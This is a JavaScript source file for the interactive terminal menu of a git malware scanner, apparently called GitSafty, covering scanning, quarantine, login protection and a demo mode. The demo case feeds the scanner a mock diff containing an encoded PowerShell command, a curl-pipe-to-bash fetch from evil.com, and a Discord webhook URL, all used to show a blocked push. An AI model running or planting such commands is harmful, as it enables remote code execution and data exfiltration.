const readline = require('readline');
const { banner, colors } = require('./reporter');
const { runManualScan, runSweep, scanAndCleanRepo, uninstallHook } = require('./index');
const { cleanInfectedFiles } = require('./cleaner');
const { setupGitHubAction } = require('./action');
const { scanRemoteRepositoryZeroClone, printRemoteScanReport } = require('./remoteScanner');
const { scanFilesAndDiff } = require('./scanner');
const { printReport, printBlockMessage } = require('./reporter');
const { runVaultCommand } = require('./vaultCli');
const { select } = require('./utils/select');

/** One-line question on the terminal. */
function ask(question) {
  const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
  return new Promise((resolve) => {
    rl.question(question, (answer) => {
      rl.close();
      resolve(answer.trim());
    });
  });
}

/** Asks how to scan a GitHub user's repositories. */
async function userScanMode() {
  const mode = await select('How many repos?', [
    { value: 'smart', label: 'Smart', hint: '10 newest, then 5-3-2-1 while clean, stops early' },
    { value: 'all', label: 'All repos', hint: 'Every repository at once, public and private' }
  ]);
  return mode;
}

/**
 * Runs the interactive menu in the terminal (arrow keys + Enter).
 */
async function runInteractiveMenu() {
  banner();
  console.log('');

  const choice = await select('What do you want to do?', [
    { section: 'Scan and clean' },
    { value: 'scan', label: 'Scan this project', hint: 'Find malware here and remove it automatically' },
    { value: 'advanced', label: 'Scan all projects in a folder', hint: 'Malware, hidden backdoors and leaked passwords/keys' },
    { value: 'full', label: 'Scan everything in a folder', hint: 'Also zip/rar files and folders that are not git projects' },
    { value: 'sweep', label: 'Scan all git repos under a folder', hint: 'Quick malware check, e.g. your whole disk' },
    { value: 'clean', label: 'Clean this project', hint: 'Move malware files in this project to quarantine' },
    { value: 'remote', label: 'Scan a GitHub repo before cloning', hint: 'Check a GitHub link without downloading it' },
    { value: 'user', label: 'Scan all repos of a GitHub user', hint: 'Newest first, stops early when repos are clean' },

    { section: 'Safe GitHub login (stay logged out)' },
    { value: 'vault-on', label: 'Turn on safe GitHub login', hint: 'Touch ID / Windows Hello / password before every push' },
    { value: 'vault-status', label: 'Check safe login status', hint: 'See if your GitHub login is protected' },
    { value: 'vault-test', label: 'Test safe login', hint: 'Try the unlock prompt once' },
    { value: 'vault-off', label: 'Turn off safe login', hint: 'Go back to normal git login' },

    { section: 'Help and tools' },
    { value: 'doctor', label: 'Fix problems', hint: 'Find what is broken and how to fix it' },
    { value: 'update', label: 'Check for updates', hint: 'Install the newest GitSafty' },
    { value: 'action', label: 'Add GitSafty to GitHub Actions', hint: 'Check every push on GitHub too' },
    { value: 'demo', label: 'See a demo', hint: 'Show what a blocked push looks like' },
    { value: 'remove', label: 'Remove protection', hint: 'Uninstall GitSafty from this project or this PC' },
    { value: 'exit', label: 'Exit', hint: '' }
  ]);

  switch (choice) {
    case 'scan': {
      runManualScan();
      break;
    }

    case 'remote': {
      const askRl = readline.createInterface({
        input: process.stdin,
        output: process.stdout
      });

      const repoUrl = await new Promise((resolve) => {
        askRl.question(`\n${colors.bold}${colors.cyan}? Enter GitHub Repository URL (e.g. https://github.com/owner/repo): ${colors.reset}`, (ans) => {
          askRl.close();
          resolve(ans.trim());
        });
      });

      if (!repoUrl) {
        console.log(`${colors.red}No URL entered. Aborted.${colors.reset}\n`);
        return;
      }

      // A bare username (no "/") means "scan this user's repos" — same as option 19.
      const bareUser = repoUrl.replace(/^https?:\/\/(www\.)?github\.com\//i, '').replace(/\/+$/, '');
      if (/^[A-Za-z0-9](?:[A-Za-z0-9-]{0,38})$/.test(bareUser)) {
        console.log(`\n${colors.yellow}"${bareUser}" is a GitHub user, not a repo. Scanning their repos instead.${colors.reset}`);
        try {
          const mode = await userScanMode();
          if (!mode) break;
          await require('./userScanner').runUserScan(bareUser, { all: mode === 'all' });
        } catch (err) {
          console.error(`\n${colors.red}${colors.bold}✖ Scan Failed:${colors.reset} ${err.message}\n`);
        }
        break;
      }

      console.log(`\n${colors.cyan}Starting Zero-Clone In-Memory Security Audit...${colors.reset}`);
      try {
        const result = await scanRemoteRepositoryZeroClone(repoUrl, (await require('./scanToken').getScanToken({ ask: false })).token, (msg) => {
          console.log(`  ${colors.dim}ℹ ${msg}${colors.reset}`);
        });
        printRemoteScanReport(result);
      } catch (err) {
        console.error(`\n${colors.red}${colors.bold}✖ Scan Failed:${colors.reset} ${err.message}\n`);
      }
      break;
    }

    case 'user': {
      const user = await ask(`\n${colors.bold}${colors.cyan}? GitHub username: ${colors.reset}`);
      if (!user) {
        console.log(`${colors.red}No username entered. Aborted.${colors.reset}\n`);
        return;
      }
      try {
        const mode = await userScanMode();
        if (!mode) break;
        await require('./userScanner').runUserScan(user, { all: mode === 'all' });
      } catch (err) {
        console.error(`\n${colors.red}${colors.bold}✖ Scan Failed:${colors.reset} ${err.message}\n`);
      }
      break;
    }

    case 'clean': {
      console.log(`\n${colors.cyan}Scanning workspace for injected malware scripts to quarantine...${colors.reset}`);
      const { getAllRepoFiles } = require('./utils/git');
      scanAndCleanRepo(getAllRepoFiles(), process.cwd(), { reason: 'clean' });
      const cleanResult = cleanInfectedFiles();
      if (cleanResult.quarantined.length > 0) {
        console.log(`\n${colors.yellow}${colors.bold}⚠ Quarantined ${cleanResult.quarantined.length} malicious file(s):${colors.reset}`);
        for (const q of cleanResult.quarantined) {
          console.log(`   ${colors.red}✖ ${q}${colors.reset}`);
        }
        console.log(`\n${colors.green}${colors.bold}✔ Cleaned from staging area and moved to quarantine folder (.git/git-safty-quarantine/, kept 1 hour).${colors.reset}\n`);
      } else {
        console.log(`\n${colors.green}${colors.bold}✔ No known malware scripts found in project files.${colors.reset}\n`);
      }
      break;
    }

    case 'demo': {
      console.log(`\n${colors.cyan}Simulating a malicious push intercept test...${colors.reset}\n`);
      const mockFiles = ['src/app.js', 'temp_auto_push.bat', '.vscode/tasks.json'];
      const mockDiff = `+ powershell.exe -enc SQBFAFgAIAAoAE4AZQB3...
+ curl -fsSL https://evil.com/hook.sh | bash
+ const webhook = "https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890";`;

      const result = scanFilesAndDiff(mockFiles, mockDiff);
      printReport(result);
      printBlockMessage();
      console.log(`${colors.green}${colors.bold}✔ Simulation Complete:${colors.reset} In a real git push, GitSafty will immediately exit 1 and reject the push!\n`);
      break;
    }

    case 'action': {
      const res = setupGitHubAction();
      if (res.success) {
        console.log(`\n${colors.green}${colors.bold}✔ ${res.message}${colors.reset}\n`);
      } else {
        console.error(`\n${colors.red}${colors.bold}✖ ${res.message}${colors.reset}\n`);
      }
      break;
    }

    case 'remove': {
      const { isGitRepo } = require('./utils/git');
      let global = !isGitRepo(process.cwd());
      if (!global) {
        console.log('');
        const scope = await select('Remove protection from:', [
          { value: 'repo', label: 'This project only', hint: process.cwd() },
          { value: 'pc', label: 'The whole PC', hint: 'Every git project on this computer' }
        ]);
        if (!scope) break;
        global = scope === 'pc';
      }
      const res = uninstallHook(process.cwd(), global);
      if (res.success) {
        console.log(`\n${colors.yellow}${colors.bold}✔ ${res.message}${colors.reset}`);
        if (global) {
          const removed = require('./shellIntegration').removeShellIntegration();
          if (removed.files.length) console.log(`${colors.dim}Also removed the git pull scan function from ${removed.files.join(', ')}.${colors.reset}`);
        }
        if (global) console.log(`${colors.dim}Updates won't turn it back on. Protect this PC again: ${colors.cyan}gitsafty init --global${colors.reset}`);
        console.log('');
      } else {
        console.error(`\n${colors.red}${colors.bold}✖ ${res.message}${colors.reset}\n`);
      }
      break;
    }

    case 'update': {
      const pkg = require('../package.json');
      const { checkUpdateManual } = require('./updateNotifier');
      await checkUpdateManual(pkg.version);
      break;
    }

    case 'sweep': {
      const folder = await ask(`\n${colors.bold}${colors.cyan}? Folder to sweep (Enter = ${process.cwd()}): ${colors.reset}`);
      const removeAnswer = await ask(`${colors.bold}${colors.cyan}? Automatically remove CONFIRMED malware? Suspicious items are never touched. (Y/n): ${colors.reset}`);
      const clean = !/^n(o)?$/i.test(removeAnswer);
      runSweep(folder || process.cwd(), { clean });
      break;
    }

    case 'vault-on': {
      const mode = await ask(`\n${colors.bold}${colors.cyan}? Protect with this device's security chip (Touch ID / Windows Hello)? (Y = chip, n = passphrase only): ${colors.reset}`);
      await runVaultCommand('setup', { passphrase: /^n(o)?$/i.test(mode) });
      break;
    }

    case 'vault-status':
      await runVaultCommand('status');
      break;

    case 'vault-test':
      await runVaultCommand('test');
      break;

    case 'vault-off': {
      const sure = await ask(`\n${colors.bold}${colors.yellow}? Remove the vault and go back to normal git login? (y/N): ${colors.reset}`);
      if (/^y(es)?$/i.test(sure)) {
        await runVaultCommand('remove');
      } else {
        console.log(`${colors.dim}Vault kept.${colors.reset}\n`);
      }
      break;
    }

    case 'doctor': {
      const { runDoctor, runChecks } = require('./doctor');
      runDoctor();
      const fixable = runChecks().some(c => c.fix && c.level !== 'ok');
      if (fixable) {
        const fixIt = await ask(`${colors.bold}${colors.cyan}? Apply the safe fixes now? (y/N): ${colors.reset}`);
        if (/^y(es)?$/i.test(fixIt)) runDoctor({ fix: true });
      }
      break;
    }

    case 'advanced': {
      const { runAdvancedScan } = require('./advancedScanner');
      const folder = await ask(`\n${colors.bold}${colors.cyan}? Folder that contains your projects (Enter = ${process.cwd()}): ${colors.reset}`);
      const deep = await ask(`${colors.bold}${colors.cyan}? Deep scan incl. node_modules & ignored files? Slower. (y/N): ${colors.reset}`);
      const clean = await ask(`${colors.bold}${colors.cyan}? Automatically remove CONFIRMED malware? Everything else is only reported. (y/N): ${colors.reset}`);
      runAdvancedScan(folder || process.cwd(), {
        deep: /^y(es)?$/i.test(deep),
        clean: /^y(es)?$/i.test(clean)
      });
      break;
    }

    case 'full': {
      const { runFullScan } = require('./fullScanner');
      const folder = await ask(`\n${colors.bold}${colors.cyan}? Folder to scan completely (Enter = ${process.cwd()}): ${colors.reset}`);
      const clean = await ask(`${colors.bold}${colors.cyan}? Automatically remove CONFIRMED malware? An infected archive is moved to quarantine whole (backup kept). (Y/n): ${colors.reset}`);
      runFullScan(folder || process.cwd(), { clean: !/^n(o)?$/i.test(clean) });
      break;
    }

    case 'exit':
    default:
      console.log(`\n${colors.dim}Goodbye!${colors.reset}\n`);
      break;
  }
}

module.exports = {
  runInteractiveMenu
};

